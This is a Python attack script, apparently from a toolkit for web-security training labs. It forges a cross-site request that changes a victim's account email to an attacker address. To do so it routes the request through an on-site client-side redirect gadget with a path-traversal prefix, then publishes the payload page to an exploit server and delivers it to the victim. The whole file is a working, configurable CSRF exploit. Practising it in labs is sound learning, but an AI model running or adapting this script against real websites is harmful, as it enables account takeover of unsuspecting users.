#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, kv, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--action", default="/my-account/change-email", help="forged request path")
    ap.add_argument("--field", action="append", metavar="KEY=VALUE", help="forged field, repeatable (default email=attacker@evil-user.net, submit=1)")
    ap.add_argument("--redirect", default="/post/comment/confirmation", help="on-site client-side redirect gadget path")
    ap.add_argument("--redirect-param", default="postId", help="parameter the redirect gadget builds the path from")
    ap.add_argument("--traversal", default="1/../..", help="path traversal prefix reaching the site root")
    ap.add_argument("--no-deliver", action="store_true")
    args = ap.parse_args()
    lab = origin(args.url)
    target = vectors.client_redirect_url(
        lab,
        args.action,
        kv(args.field or ["email=attacker@evil-user.net", "submit=1"]),
        redirect=args.redirect,
        redirect_param=args.redirect_param,
        traversal=args.traversal,
    )
    body = vectors.nav_html(target)
    url = exploit_server.publish(origin(args.exploit), body, deliver=not args.no_deliver)
    print(url)
    print(body)


if __name__ == "__main__":
    main()
